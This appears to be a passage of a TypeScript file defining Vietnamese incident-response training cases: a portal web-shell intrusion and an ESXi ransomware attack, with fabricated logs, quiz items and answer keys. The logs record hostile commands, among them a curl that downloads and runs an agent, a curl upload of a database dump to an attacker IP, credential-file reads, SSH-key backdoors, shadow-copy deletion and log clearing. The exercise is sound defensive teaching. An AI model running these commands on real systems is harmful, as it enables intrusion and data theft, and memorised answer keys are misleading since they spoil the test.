import { table } from '../lib/caseLab.ts';
import type { CaseFile } from '../lib/caseLab.ts';

/* Vụ 1 và 2. Mọi công ty, tên người, IP công cộng là giả định (dải dành cho tài liệu: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24). */

const beacon = (from: string, to: string, startMin: number, n: number, every: number, day: string) =>
  Array.from({ length: n }, (_, i) => {
    const t = startMin + i * every;
    return `${day} ${String(Math.floor(t / 60)).padStart(2, '0')}:${String(t % 60).padStart(2, '0')}:0${i % 3} | ${from} | ${to} | 443 | tcp | SF | ${1180 + (i % 4) * 7} | ${642 + (i % 3) * 5}`;
  }).join('\n');

export const CASE_WEB: CaseFile = {
  id: 'webshell',
  title: 'Cổng khách hàng chạy chậm',
  level: 'Khởi động',
  minutes: 35,
  brief: '08:20 sáng 17/11/2026 (giờ Việt Nam). NOC báo cổng hỗ trợ khách hàng chậm từ đêm qua, lưu lượng ra của máy portal01 cao bất thường lúc rạng sáng. Người quản trị ứng dụng nói: "chắc khách tải tệp nhiều thôi".',
  goal: 'Xác định có xâm nhập hay không, vào bằng đường nào, lấy gì, lan tới đâu, rồi chọn cách ngăn chặn.',
  assets: [
    ['portal01', '10.20.5.11', 'Máy chủ web cổng khách hàng (Ubuntu, nginx, PHP), vùng DMZ'],
    ['app02', '10.20.5.12', 'Máy chủ API nội bộ, cùng vùng DMZ'],
    ['db01', '10.20.6.20', 'MySQL, chứa bảng khách hàng và phiếu hỗ trợ'],
    ['bastion', '10.20.1.5', 'Máy nhảy duy nhất được phép SSH'],
  ],
  evidence: [
    {
      id: 'web', name: 'Nhật ký nginx', from: 'portal01', tool: 'access.log, tách cột', tz: 420,
      cols: ['Giờ (+07)', 'IP nguồn', 'Yêu cầu', 'Mã', 'Byte trả', 'User-Agent'],
      note: 'Nginx ghi theo giờ máy chủ, ở đây là +07. Các nguồn khác ghi UTC. Nhật ký này không ghi thân của yêu cầu POST, nên bạn thấy có tải lên nhưng không thấy nội dung.',
      rows: table('web', `
2026-11-17 01:31:09 | 192.0.2.50 | GET /wp-login.php | 404 | 162 | Mozilla/5.0 zgrab/0.x
2026-11-17 01:31:09 | 192.0.2.50 | GET /.git/config | 404 | 162 | Mozilla/5.0 zgrab/0.x
2026-11-17 01:31:10 | 192.0.2.50 | GET /phpmyadmin/ | 404 | 162 | Mozilla/5.0 zgrab/0.x
2026-11-17 01:31:10 | 192.0.2.50 | GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php | 404 | 162 | Mozilla/5.0 zgrab/0.x
2026-11-17 01:31:11 | 192.0.2.50 | POST /cgi-bin/luci/ | 404 | 162 | Mozilla/5.0 zgrab/0.x
2026-11-17 01:44:52 | 10.20.9.41 | GET /support/ticket/8836 | 200 | 18233 | Mozilla/5.0 (Windows NT 10.0; Win64; x64)
2026-11-17 01:58:20 | 203.0.113.77 | GET /support/new | 200 | 9120 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 02:03:41 | 203.0.113.77 | POST /support/upload.php | 415 | 88 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 02:06:17 | 203.0.113.77 | POST /support/upload.php | 415 | 88 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 02:10:02 | 10.20.9.17 | GET /support/ticket/8840 | 200 | 17101 | Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)
up# 2026-11-17 02:14:33 | 203.0.113.77 | POST /support/upload.php | 200 | 61 | Mozilla/5.0 (X11; Linux x86_64)
sh1# 2026-11-17 02:14:58 | 203.0.113.77 | GET /uploads/2026/inv_8841.php?c=id | 200 | 54 | Mozilla/5.0 (X11; Linux x86_64)
sh2# 2026-11-17 02:15:40 | 203.0.113.77 | POST /uploads/2026/inv_8841.php | 200 | 1312 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 02:16:05 | 203.0.113.77 | POST /uploads/2026/inv_8841.php | 200 | 402 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 02:19:30 | 203.0.113.77 | POST /uploads/2026/inv_8841.php | 200 | 77 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 02:31:48 | 10.20.9.41 | GET /uploads/2026/inv_8839.pdf | 200 | 481220 | Mozilla/5.0 (Windows NT 10.0; Win64; x64)
2026-11-17 03:02:11 | 203.0.113.77 | POST /uploads/2026/inv_8841.php | 200 | 51 | Mozilla/5.0 (X11; Linux x86_64)
2026-11-17 05:40:12 | 192.0.2.50 | GET /robots.txt | 200 | 31 | Mozilla/5.0 zgrab/0.x
2026-11-17 07:55:03 | 10.20.9.17 | GET /support/ticket/8842 | 504 | 167 | Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)`),
    },
    {
      id: 'aud', name: 'Lệnh đã chạy (auditd)', from: 'portal01', tool: 'ausearch -k exec -i, rút gọn cột', tz: 0,
      cols: ['Giờ (UTC)', 'uid', 'Tiến trình cha', 'Lệnh'],
      note: 'Có bảng này là nhờ người quản trị đã đặt luật auditd ghi execve với khóa "exec". Không có luật đó thì phần lớn vụ web shell chỉ còn lại nhật ký web.',
      rows: table('aud', `
2026-11-16 18:45:01 | root | cron | /usr/sbin/logrotate /etc/logrotate.conf
2026-11-16 19:00:01 | www-data | cron | php /var/www/portal/artisan schedule:run
id# 2026-11-16 19:14:58 | www-data | php-fpm8.3 | sh -c id
2026-11-16 19:15:40 | www-data | php-fpm8.3 | sh -c uname -a; ls -la /var/www/portal
env# 2026-11-16 19:16:05 | www-data | php-fpm8.3 | sh -c cat /var/www/portal/.env
2026-11-16 19:17:22 | www-data | php-fpm8.3 | sh -c find / -name id_* -readable
touch# 2026-11-16 19:19:30 | www-data | php-fpm8.3 | sh -c touch -r /var/www/portal/index.php /var/www/portal/uploads/2026/inv_8841.php
dl# 2026-11-16 19:21:07 | www-data | php-fpm8.3 | sh -c curl -sk https://198.51.100.23/a -o /tmp/.X11/agent; chmod 755 /tmp/.X11/agent
2026-11-16 19:21:19 | www-data | sh | /tmp/.X11/agent
cron# 2026-11-16 19:24:50 | www-data | agent | crontab /tmp/.X11/c
2026-11-16 20:00:01 | www-data | cron | php /var/www/portal/artisan schedule:run
ssh1# 2026-11-16 20:04:12 | www-data | agent | ssh -i /var/www/.ssh/id_deploy deploy@10.20.6.20
ssh2# 2026-11-16 20:05:31 | www-data | agent | ssh -i /var/www/.ssh/id_deploy deploy@10.20.5.12
dump# 2026-11-16 20:22:40 | www-data | agent | mysqldump -h 10.20.6.20 -u portal_app -p[ẩn] portal customers tickets
tar# 2026-11-16 20:31:15 | www-data | agent | gzip -9 /tmp/.X11/p.sql
up# 2026-11-16 20:33:02 | www-data | agent | curl -sk -T /tmp/.X11/p.sql.gz https://198.51.100.23/u/
2026-11-16 20:58:44 | www-data | agent | rm -f /tmp/.X11/p.sql.gz
2026-11-16 21:00:01 | www-data | cron | php /var/www/portal/artisan schedule:run`),
    },
    {
      id: 'fs', name: 'Mốc thời gian tệp', from: 'portal01', tool: 'stat, chạy trên bản sao chỉ đọc', tz: null,
      cols: ['Đường dẫn', 'Chủ', 'Kích thước', 'mtime (UTC)', 'ctime (UTC)'],
      note: 'mtime là lúc nội dung đổi, người dùng thường sửa được bằng lệnh touch. ctime là lúc inode đổi, không sửa được bằng lệnh thông thường.',
      rows: table('fs', `
/var/www/portal/index.php | deploy | 2210 | 2024-03-02 04:10:22 | 2026-08-11 02:00:41
/var/www/portal/support/upload.php | deploy | 4871 | 2026-08-11 02:00:39 | 2026-08-11 02:00:41
/var/www/portal/uploads/2026/inv_8839.pdf | www-data | 481220 | 2026-11-16 09:12:08 | 2026-11-16 09:12:08
ws# /var/www/portal/uploads/2026/inv_8841.php | www-data | 733 | 2024-03-02 04:10:22 | 2026-11-16 19:19:30
/var/www/portal/uploads/2026/inv_8842.pdf | www-data | 90112 | 2026-11-17 00:51:30 | 2026-11-17 00:51:30
/var/www/.ssh/id_deploy | www-data | 411 | 2025-05-20 03:30:00 | 2025-05-20 03:30:00
ag# /tmp/.X11/agent | www-data | 5812224 | 2026-11-16 19:21:07 | 2026-11-16 19:21:07
ct# /var/spool/cron/crontabs/www-data | www-data | 212 | 2026-11-16 19:24:50 | 2026-11-16 19:24:50`),
    },
    {
      id: 'ssh', name: 'Nhật ký SSH gộp', from: 'portal01, app02, db01', tool: 'auth.log từ máy chủ log tập trung', tz: 0,
      cols: ['Giờ (UTC)', 'Máy', 'Sự kiện'],
      note: 'Nhật ký được đẩy về máy chủ log riêng nên kẻ tấn công trên portal01 không xóa được.',
      rows: table('ssh', `
2026-11-16 09:02:11 | portal01 | Accepted publickey for ngan.ha from 10.20.1.5 port 50112
2026-11-16 15:20:40 | portal01 | Failed password for invalid user admin from 192.0.2.50 port 41022
2026-11-16 15:20:43 | portal01 | Failed password for invalid user oracle from 192.0.2.50 port 41040
2026-11-16 15:20:47 | portal01 | Failed password for root from 192.0.2.50 port 41061
f1# 2026-11-16 20:04:12 | db01 | Connection closed by authenticating user deploy 10.20.5.11 port 38810 [preauth]
ok# 2026-11-16 20:05:31 | app02 | Accepted publickey for deploy from 10.20.5.11 port 38822
sudo# 2026-11-16 20:07:02 | app02 | sudo: deploy : COMMAND=/usr/bin/systemctl status api
key# 2026-11-16 20:09:48 | app02 | sudo: deploy : COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys
2026-11-17 01:12:09 | portal01 | Accepted publickey for ngan.ha from 10.20.1.5 port 50977`),
    },
    {
      id: 'flow', name: 'Kết nối mạng (Zeek conn)', from: 'Cảm biến ở biên DMZ', tool: 'zeek-cut, đổi giờ sang dạng đọc được', tz: 0,
      cols: ['Giờ (UTC)', 'Nguồn', 'Đích', 'Cổng', 'Giao thức', 'Trạng thái', 'Byte gửi đi', 'Byte nhận về'],
      note: 'SF là kết nối mở và đóng bình thường, S0 là có gửi mà không ai trả lời, REJ là bị từ chối. Bảng cho biết ai nói với ai và bao nhiêu byte, không cho biết nội dung.',
      rows: table('flow', `
2026-11-16 19:02:10 | 10.20.5.11 | 10.20.6.20 | 3306 | tcp | SF | 20110 | 88012
dl# 2026-11-16 19:21:07 | 10.20.5.11 | 198.51.100.23 | 443 | tcp | SF | 902 | 5831002
b1# ${beacon('10.20.5.11', '198.51.100.23', 19 * 60 + 25, 7, 5, '2026-11-16')}
2026-11-16 20:04:12 | 10.20.5.11 | 10.20.6.20 | 22 | tcp | SF | 2010 | 2212
2026-11-16 20:05:31 | 10.20.5.11 | 10.20.5.12 | 22 | tcp | SF | 40211 | 31880
db# 2026-11-16 20:22:40 | 10.20.5.11 | 10.20.6.20 | 3306 | tcp | SF | 4102 | 2684354560
ex# 2026-11-16 20:33:02 | 10.20.5.11 | 198.51.100.23 | 443 | tcp | SF | 432013312 | 18840
ap# 2026-11-16 20:40:00 | 10.20.5.12 | 198.51.100.23 | 443 | tcp | SF | 1180 | 642
ap2# 2026-11-16 20:45:01 | 10.20.5.12 | 198.51.100.23 | 443 | tcp | SF | 1187 | 647
2026-11-16 21:10:00 | 10.20.5.11 | 192.0.2.10 | 123 | udp | SF | 48 | 48`),
    },
  ],
  stages: [
    {
      title: 'Xác nhận', asks: [
        { id: 'ip', kind: 'text', title: 'IP nào đã tải được tệp độc lên cổng hỗ trợ?', placeholder: 'x.x.x.x', accept: ['203.0.113.77'], proof: ['web:up', 'web:sh1'], hint: 'Lọc nhật ký nginx theo "upload.php 200". So với IP chỉ toàn nhận mã 404.', explain: '192.0.2.50 là máy quét tự động: nhiều đường dẫn, toàn 404, user-agent của công cụ quét. Nó ồn nhưng vô hại. 203.0.113.77 thử tải lên, bị 415 hai lần, rồi được 200, và ngay sau đó gọi tệp vừa tải.' },
        { id: 'path', kind: 'text', title: 'Đường dẫn đầy đủ trên đĩa của web shell?', placeholder: '/var/www/...', accept: ['/var/www/portal/uploads/2026/inv_8841.php', '/uploads/2026/inv_8841.php', 'inv_8841.php'], proof: ['web:sh1', 'fs:ws'], hint: 'Thư mục uploads chỉ nên có PDF.', explain: 'Một tệp .php nằm trong thư mục tải lên, được gọi với tham số c=id, và máy chạy lệnh id đúng giây đó. Ba nguồn khớp nhau thì mới gọi là web shell.' },
        { id: 'when', kind: 'text', title: 'Tệp được tải lên lúc mấy giờ UTC? (HH:MM)', placeholder: 'HH:MM', accept: ['19:14', '19:14:33', '2026-11-16 19:14', '2026-11-16 19:14:33'], proof: ['web:up', 'aud:id'], hint: 'Nginx ghi giờ +07. Trừ bảy tiếng, chú ý đổi cả ngày.', explain: '02:14:33 ngày 17/11 giờ Việt Nam là 19:14:33 ngày 16/11 UTC. Lệnh id trong auditd lúc 19:14:58 UTC khớp với yêu cầu 02:14:58 trong nginx: đó là cách kiểm tra bạn đổi múi giờ đúng.' },
        { id: 'stomp', kind: 'pick', title: 'mtime của web shell là tháng 3/2024. Kết luận nào đúng?', proof: ['fs:ws', 'aud:touch'], hint: 'So mtime với ctime, và tìm lệnh touch.', explain: 'touch -r chép mốc thời gian của index.php sang web shell. ctime đúng bằng giây chạy lệnh touch. Khi săn web shell, lọc theo ctime và so với lịch triển khai, đừng chỉ tìm "tệp mới sửa".', options: [
          { text: 'Web shell đã nằm đó từ tháng 3/2024, bị xâm nhập hơn hai năm', ok: false, why: 'Nhật ký nginx ghi lúc tải lên, và ctime là tháng 11/2026.' },
          { text: 'Mốc thời gian đã bị làm giả để lẫn với tệp cũ', ok: true, why: 'mtime trùng khít từng giây với index.php, ctime lộ lúc sửa.' },
          { text: 'Đồng hồ máy chủ chạy sai', ok: false, why: 'Các tệp khác và nhật ký khớp nhau.' },
        ] },
      ],
    },
    {
      title: 'Phân tích', asks: [
        { id: 'c2', kind: 'text', title: 'Địa chỉ máy điều khiển (C2)?', placeholder: 'x.x.x.x', accept: ['198.51.100.23', '198.51.100.23:443'], proof: ['aud:dl', 'flow:dl'], hint: 'Xem lệnh curl trong auditd.', explain: 'Khác với IP tải web shell. Kẻ tấn công thường dùng hạ tầng riêng cho từng giai đoạn; chỉ chặn 203.0.113.77 thì agent vẫn liên lạc được.' },
        { id: 'int', kind: 'text', title: 'Agent gọi về đều đặn mỗi bao nhiêu phút?', placeholder: 'số phút', accept: ['5', '5 phút', '5p'], proof: ['flow:b1'], hint: 'Lọc bảng kết nối theo IP điều khiển, nhìn cột giờ và cột byte.', explain: 'Mỗi 5 phút một lần, gần 1,2 KB đi và 0,65 KB về. Nhịp đều và kích thước gần như không đổi là dấu hiệu beacon, kể cả khi nội dung đã mã hóa.' },
        { id: 'persist', kind: 'multi', title: 'Kẻ tấn công còn đường quay lại nào? Chọn đủ.', proof: ['fs:ws', 'fs:ct', 'ssh:key'], hint: 'Ba thứ, trên hai máy.', explain: 'Xóa web shell mà để crontab và khóa SSH thì coi như chưa dọn. Lỗi trong upload.php cũng là đường vào nếu chưa vá.', options: [
          { text: 'Web shell trong thư mục uploads của portal01', ok: true, why: 'Vẫn còn trên đĩa.' },
          { text: 'Crontab của www-data trên portal01', ok: true, why: 'Tạo lúc 19:24:50, từ tiến trình agent.' },
          { text: 'Khóa SSH thêm vào root trên app02', ok: true, why: 'tee -a /root/.ssh/authorized_keys lúc 20:09:48.' },
          { text: 'Tài khoản root của db01', ok: false, why: 'Lần SSH vào db01 bị đóng trước khi xác thực xong.' },
        ] },
      ],
    },
    {
      title: 'Phạm vi', asks: [
        { id: 'second', kind: 'text', title: 'Ngoài portal01, máy nào đã bị chiếm quyền?', placeholder: 'tên máy', accept: ['app02', '10.20.5.12'], proof: ['ssh:ok', 'ssh:key', 'flow:ap'], hint: 'Khóa id_deploy được thử trên hai máy. Máy nào trả lời "Accepted"? Máy nào bắt đầu gọi C2?', explain: 'app02 nhận khóa deploy, cho sudo, và từ 20:40 chính nó gọi về C2. db01 từ chối SSH, nhưng vẫn bị đọc dữ liệu qua cổng 3306 bằng mật khẩu trong .env. Hai kiểu ảnh hưởng khác nhau, ghi riêng trong báo cáo.' },
        { id: 'size', kind: 'text', title: 'Khoảng bao nhiêu MB đã ra ngoài trong lần gửi tệp? (làm tròn, 1 MB = 1.048.576 byte)', placeholder: 'số MB', accept: ['412', '412 mb', '412mb'], proof: ['flow:ex', 'aud:up'], hint: '432.013.312 chia 1.048.576.', explain: '432.013.312 byte là 412 MB nén. Dữ liệu đọc từ cơ sở dữ liệu là 2,5 GB trước khi nén, khớp với mức nén của tệp SQL.' },
        { id: 'claim', kind: 'pick', title: 'Câu nào được phép viết vào báo cáo?', proof: ['aud:dump', 'aud:up', 'flow:ex'], hint: 'Viết đúng mức mà bằng chứng đỡ được.', explain: 'Ba nguồn độc lập khớp: lệnh xuất hai bảng, lệnh gửi, và lượng byte. Đủ để nói dữ liệu đã bị lấy. Chưa đủ để nói "toàn bộ cơ sở dữ liệu" hay "đã bị bán".', options: [
          { text: 'Chưa có bằng chứng dữ liệu khách hàng bị lấy', ok: false, why: 'Có, rất rõ.' },
          { text: 'Bảng customers và tickets đã bị xuất và gửi ra 198.51.100.23 lúc 20:33 UTC, khoảng 412 MB nén', ok: true, why: 'Mỗi chữ đều có dòng nhật ký đỡ.' },
          { text: 'Toàn bộ cơ sở dữ liệu đã bị lộ trên Internet', ok: false, why: 'Lệnh chỉ nêu hai bảng, và chưa thấy bị công bố.' },
        ] },
      ],
    },
    {
      title: 'Quyết định', asks: [
        { id: 'contain', kind: 'multi', title: 'Bây giờ là 08:45. Bốn việc làm ngay trong 30 phút tới?', proof: ['flow:ap', 'aud:env'], hint: 'Cắt đường ra, giữ bằng chứng, khóa thứ đã lộ.', explain: 'Cô lập cả hai máy cùng lúc, nếu cắt một máy thì kẻ tấn công biết và dùng máy kia. Mật khẩu trong .env đã lộ nên phải đổi kể cả khi portal01 đã bị cách ly.', options: [
          { text: 'Chuyển portal01 và app02 sang VLAN cách ly cùng lúc, vẫn để bật', ok: true, why: 'Dừng tác hại và giữ bộ nhớ.' },
          { text: 'Chặn 198.51.100.23 và 203.0.113.77 ở biên, tìm máy khác từng nói chuyện với chúng', ok: true, why: 'Chặn đi kèm quét phạm vi.' },
          { text: 'Thu bộ nhớ và ảnh đĩa của hai máy trước khi dựng lại', ok: true, why: 'Agent đang chạy trong RAM.' },
          { text: 'Đổi mật khẩu portal_app, thu hồi khóa id_deploy ở mọi máy', ok: true, why: 'Hai bí mật đã lộ.' },
          { text: 'Xóa inv_8841.php rồi khởi động lại nginx', ok: false, why: 'Mất bằng chứng, còn crontab và khóa SSH.' },
          { text: 'Truy cập 198.51.100.23 từ máy công ty để xem nó là gì', ok: false, why: 'Lộ rằng bạn đã phát hiện, và có thể phạm luật.' },
        ] },
        { id: 'root', kind: 'pick', title: 'Nguyên nhân gốc cần sửa để vụ này không lặp lại?', proof: ['web:up', 'fs:ws'], hint: 'Hỏi "vì sao" thêm vài lần sau chữ "web shell".', explain: 'Cần sửa cả chuỗi: kiểm tra loại tệp phía máy chủ, lưu tệp ngoài thư mục web, và cấu hình nginx không chạy PHP trong uploads. Chỉ một trong ba thứ này đúng là vụ này không xảy ra.', options: [
          { text: 'Người dùng đặt mật khẩu yếu', ok: false, why: 'Không có đăng nhập nào bị đoán.' },
          { text: 'Chức năng tải lên nhận tệp .php, và máy chủ cho chạy PHP trong thư mục uploads', ok: true, why: 'Hai lỗi cộng lại thành quyền chạy lệnh.' },
          { text: 'Thiếu phần mềm diệt virus', ok: false, why: 'Có thể giúp phát hiện, không phải nguyên nhân gốc.' },
        ] },
      ],
    },
  ],
  reportChecks: ['Nêu kết luận ở câu đầu: có xâm nhập, dữ liệu khách hàng đã ra ngoài', 'Mốc thời gian ghi rõ múi giờ', 'Tách rõ máy bị chiếm quyền (portal01, app02) với máy bị đọc dữ liệu (db01)', 'Nêu điều chưa biết: nội dung cụ thể từng bản ghi, việc làm trên app02 sau 20:09', 'Nêu đã làm gì và cần lãnh đạo quyết gì', 'Nhắc nghĩa vụ thông báo dữ liệu cá nhân, chuyển pháp chế'],
  report: 'KẾT LUẬN. Cổng khách hàng bị xâm nhập từ 19:14 UTC ngày 16/11 (02:14 ngày 17/11 giờ VN). Dữ liệu hai bảng customers và tickets, khoảng 412 MB nén, đã bị gửi ra ngoài lúc 20:33 UTC. Độ tin cậy: cao.\n\nDIỄN BIẾN. Kẻ tấn công lợi dụng chức năng tải tệp để đặt web shell (inv_8841.php), đọc mật khẩu cơ sở dữ liệu trong tệp .env, cài agent gọi về 198.51.100.23 mỗi 5 phút, dùng khóa SSH dùng chung để sang app02 và tạo cửa quay lại ở đó, rồi xuất dữ liệu từ db01.\n\nPHẠM VI. Bị chiếm quyền: portal01, app02. Bị đọc dữ liệu: db01 (SSH vào db01 thất bại). Đã quét các máy còn lại theo hai IP và tên tệp, kết quả đang cập nhật.\n\nCHƯA BIẾT. Kẻ tấn công làm gì trên app02 sau 20:09 UTC vì máy này chưa bật ghi lệnh. Số khách hàng bị ảnh hưởng đang đối chiếu.\n\nĐÃ LÀM. Cách ly hai máy, chặn hai IP, đổi mật khẩu và thu hồi khóa, thu bộ nhớ và ảnh đĩa.\n\nCẦN QUYẾT. (1) Dừng cổng khách hàng tới khi dựng lại từ bản sạch, ước tính do đội ứng dụng đưa. (2) Pháp chế xác định nghĩa vụ thông báo về dữ liệu cá nhân và sự cố. (3) Nội dung trả lời khách.',
  attack: [
    ['Initial Access', 'T1190 Exploit Public-Facing Application', 'POST upload.php 200'],
    ['Persistence', 'T1505.003 Web Shell', 'inv_8841.php'],
    ['Persistence', 'T1053.003 Cron', 'crontab www-data'],
    ['Persistence', 'T1098.004 SSH Authorized Keys', 'app02, tee -a authorized_keys'],
    ['Defense Evasion (v19 tách thành Stealth)', 'T1070.006 Timestomp', 'touch -r'],
    ['Credential Access', 'T1552.001 Credentials In Files', 'cat .env'],
    ['Lateral Movement', 'T1021.004 SSH', 'id_deploy sang app02'],
    ['Exfiltration', 'T1041 Exfiltration Over C2 Channel', '412 MB tới 198.51.100.23'],
  ],
  lessons: ['Cấm chạy mã trong thư mục tải lên: cấu hình một lần, chặn cả một họ tấn công.', 'Không để một khóa SSH dùng chung cho nhiều máy nằm trên máy web.', 'Đặt luật phát hiện: php-fpm sinh ra sh hoặc curl là bất thường trên hầu hết máy web.', 'Chặn đường ra Internet mặc định của máy chủ web: agent sẽ không gọi về được.'],
  links: [['Pháp y Linux và ESXi', '/hoc/m11-linux'], ['Playbook web shell và thiết bị biên', '/hoc/m11-pb-edge']],
};

export const CASE_RANSOM: CaseFile = {
  id: 'ransom',
  title: 'Máy ảo đồng loạt tắt lúc 4 giờ sáng',
  level: 'Khó',
  minutes: 60,
  brief: '04:47 sáng 6/12/2026 (giờ Việt Nam, tức 21:47 UTC ngày 5/12). NOC thấy 31 máy ảo trên esx03 mất cùng lúc. Kỹ sư trực mở kho dữ liệu, thấy tệp .vmdk đổi đuôi và một ghi chú đòi tiền. Các máy esx khác vẫn chạy.',
  goal: 'Lần ngược từ esx03 về đường vào đầu tiên, tìm bản sao lưu còn tin được, và quyết định đuổi kẻ tấn công ra thế nào.',
  assets: [
    ['vpn01', '10.30.0.5', 'Cổng VPN cho nhân viên và nhà thầu'],
    ['jump01', '10.30.1.15', 'Máy nhảy Windows, từ đây quản trị mọi thứ'],
    ['dc01', '10.30.1.10', 'Domain controller'],
    ['file01', '10.30.1.30', 'Máy chủ tệp: hợp đồng, hồ sơ nhân sự'],
    ['bkp01', '10.30.1.40', 'Máy chủ sao lưu'],
    ['esx03', '10.30.2.13', 'Máy chủ ảo hóa ESXi'],
  ],
  evidence: [
    {
      id: 'vpn', name: 'Nhật ký VPN', from: 'vpn01', tool: 'syslog xuất từ SIEM', tz: 0,
      cols: ['Giờ (UTC)', 'Tài khoản', 'IP nguồn', 'Kết quả', 'IP cấp', 'Ghi chú'],
      note: 'SIEM giữ nhật ký VPN 30 ngày. Nhân viên phải dùng MFA; một số tài khoản nhà thầu được miễn từ năm 2024.',
      rows: table('vpn', `
2026-11-29 01:02:33 | an.tran | 192.0.2.118 | OK | 10.30.200.11 | MFA push
2026-11-30 02:15:10 | vendor.hvac | 192.0.2.77 | OK | 10.30.200.31 | không MFA, phiên 52 phút
sp1# 2026-12-01 02:40:02 | an.tran | 198.51.100.140 | FAIL | - | sai mật khẩu
sp2# 2026-12-01 02:40:09 | binh.le | 198.51.100.140 | FAIL | - | sai mật khẩu
2026-12-01 02:40:15 | chi.do | 198.51.100.140 | FAIL | - | sai mật khẩu
2026-12-01 02:40:22 | ketoan | 198.51.100.140 | FAIL | - | sai mật khẩu
2026-12-01 02:40:30 | vendor.ups | 198.51.100.140 | FAIL | - | sai mật khẩu
first# 2026-12-01 03:12:07 | vendor.hvac | 198.51.100.140 | OK | 10.30.200.44 | không MFA, phiên 4 phút
2026-12-01 08:30:51 | binh.le | 192.0.2.140 | OK | 10.30.200.12 | MFA push
2026-12-03 01:11:08 | an.tran | 192.0.2.118 | OK | 10.30.200.11 | MFA push
2026-12-04 02:20:45 | vendor.hvac | 192.0.2.77 | OK | 10.30.200.31 | không MFA, phiên 47 phút
sec# 2026-12-05 17:42:18 | vendor.hvac | 198.51.100.140 | OK | 10.30.200.44 | không MFA, phiên 4 giờ 21 phút
2026-12-05 18:05:00 | an.tran | 192.0.2.118 | OK | 10.30.200.11 | MFA push, trực đêm`),
    },
    {
      id: 'win', name: 'Sự kiện Windows gộp', from: 'jump01, dc01, file01, bkp01', tool: 'Hayabusa dfir-timeline cộng nhật ký thô, rút gọn', tz: 0,
      cols: ['Giờ (UTC)', 'Máy', 'Kênh', 'ID', 'Chi tiết'],
      note: 'Sự kiện 4624 ghi ở máy ĐÍCH. Mỗi lần đăng nhập có một LogonId; các hành động sau đó mang cùng LogonId, nhờ vậy bạn nối được "ai làm" với "từ đâu tới".',
      rows: table('win', `
2026-12-01 03:13:20 | jump01 | Security | 4625 | vendor.hvac, kiểu 10, từ 10.30.200.44, sai mật khẩu
rc# 2026-12-01 03:14:02 | jump01 | Security | 4624 | vendor.hvac, kiểu 10, từ 10.30.200.44
2026-12-04 02:31:10 | jump01 | Security | 4624 | vendor.hvac, kiểu 10, từ 10.30.200.31
rdp# 2026-12-05 17:44:31 | jump01 | Security | 4624 | vendor.hvac, kiểu 10, từ 10.30.200.44
2026-12-05 17:49:02 | jump01 | Sysmon | 1 | C:\\Windows\\System32\\net.exe group "Domain Admins" /domain, cha cmd.exe
2026-12-05 17:58:40 | jump01 | Sysmon | 11 | Tạo tệp C:\\ProgramData\\svchost.exe, bởi explorer.exe
run# 2026-12-05 17:59:12 | jump01 | Sysmon | 1 | C:\\ProgramData\\svchost.exe, PID 6120, cha explorer.exe, không chữ ký
lsa# 2026-12-05 18:11:45 | jump01 | Sysmon | 10 | Nguồn C:\\ProgramData\\svchost.exe mở đích C:\\Windows\\System32\\lsass.exe, quyền 0x1010
2026-12-05 18:12:10 | jump01 | Sysmon | 10 | Nguồn MsMpEng.exe mở đích lsass.exe, quyền 0x1000
net# 2026-12-05 18:20:33 | dc01 | Security | 4624 | svc_backup, kiểu 3, từ 10.30.1.15, LogonId 0x5A1C2F
2026-12-05 18:20:33 | dc01 | Security | 4672 | svc_backup, đặc quyền SeBackupPrivilege, LogonId 0x5A1C2F
dcs# 2026-12-05 18:21:05 | dc01 | Security | 4662 | svc_backup, LogonId 0x5A1C2F, DS-Replication-Get-Changes-All {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
2026-12-05 18:21:40 | dc01 | Security | 4662 | DC02$, LogonId 0x3E7A10, DS-Replication-Get-Changes-All {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
new# 2026-12-05 18:36:12 | dc01 | Security | 4720 | Tạo tài khoản adm_sync, bởi Administrator
da# 2026-12-05 18:36:40 | dc01 | Security | 4728 | Thêm adm_sync vào Domain Admins, bởi Administrator
2026-12-05 18:52:19 | file01 | Security | 4624 | adm_sync, kiểu 3, từ 10.30.1.15
psx# 2026-12-05 18:52:21 | file01 | System | 7045 | Cài dịch vụ PSEXESVC, tệp %SystemRoot%\\PSEXESVC.exe
rcl# 2026-12-05 19:03:55 | file01 | Sysmon | 1 | C:\\Windows\\Temp\\rc.exe copy D:\\Share remote:n --transfers 16, cha PSEXESVC.exe
2026-12-05 20:55:10 | bkp01 | Security | 4624 | adm_sync, kiểu 10, từ 10.30.1.15
vss# 2026-12-05 21:02:44 | bkp01 | Sysmon | 1 | vssadmin.exe delete shadows /all /quiet, cha cmd.exe
clr# 2026-12-05 21:31:08 | jump01 | Security | 1102 | Nhật ký Security bị xóa, bởi adm_sync`),
    },
    {
      id: 'mem', name: 'Bộ nhớ jump01', from: 'jump01, thu lúc 22:20 UTC', tool: 'Volatility 3: pstree, netscan, malware.malfind', tz: null,
      cols: ['Plugin', 'PID', 'PPID', 'Tiến trình', 'Chi tiết'],
      note: 'svchost.exe thật nằm ở C:\\Windows\\System32, cha là services.exe, và luôn có tham số -k. Lệch bất kỳ điều nào trong ba điều này là đáng ngờ.',
      rows: table('mem', `
pstree | 4 | 0 | System | nhân hệ điều hành
pstree | 712 | 604 | services.exe | C:\\Windows\\System32\\services.exe
pstree | 884 | 712 | svchost.exe | C:\\Windows\\System32\\svchost.exe -k DcomLaunch -p
pstree | 1032 | 712 | svchost.exe | C:\\Windows\\System32\\svchost.exe -k netsvcs -p
pstree | 728 | 604 | lsass.exe | C:\\Windows\\System32\\lsass.exe
pstree | 4980 | 4911 | explorer.exe | phiên 3, người dùng vendor.hvac
bad# pstree | 6120 | 4980 | svchost.exe | C:\\ProgramData\\svchost.exe
pstree | 7044 | 6120 | cmd.exe | C:\\Windows\\System32\\cmd.exe
netscan | 1032 | 712 | svchost.exe | 10.30.1.15:50233 tới 192.0.2.10:443 CLOSED
c2# netscan | 6120 | 4980 | svchost.exe | 10.30.1.15:51877 tới 203.0.113.201:443 ESTABLISHED
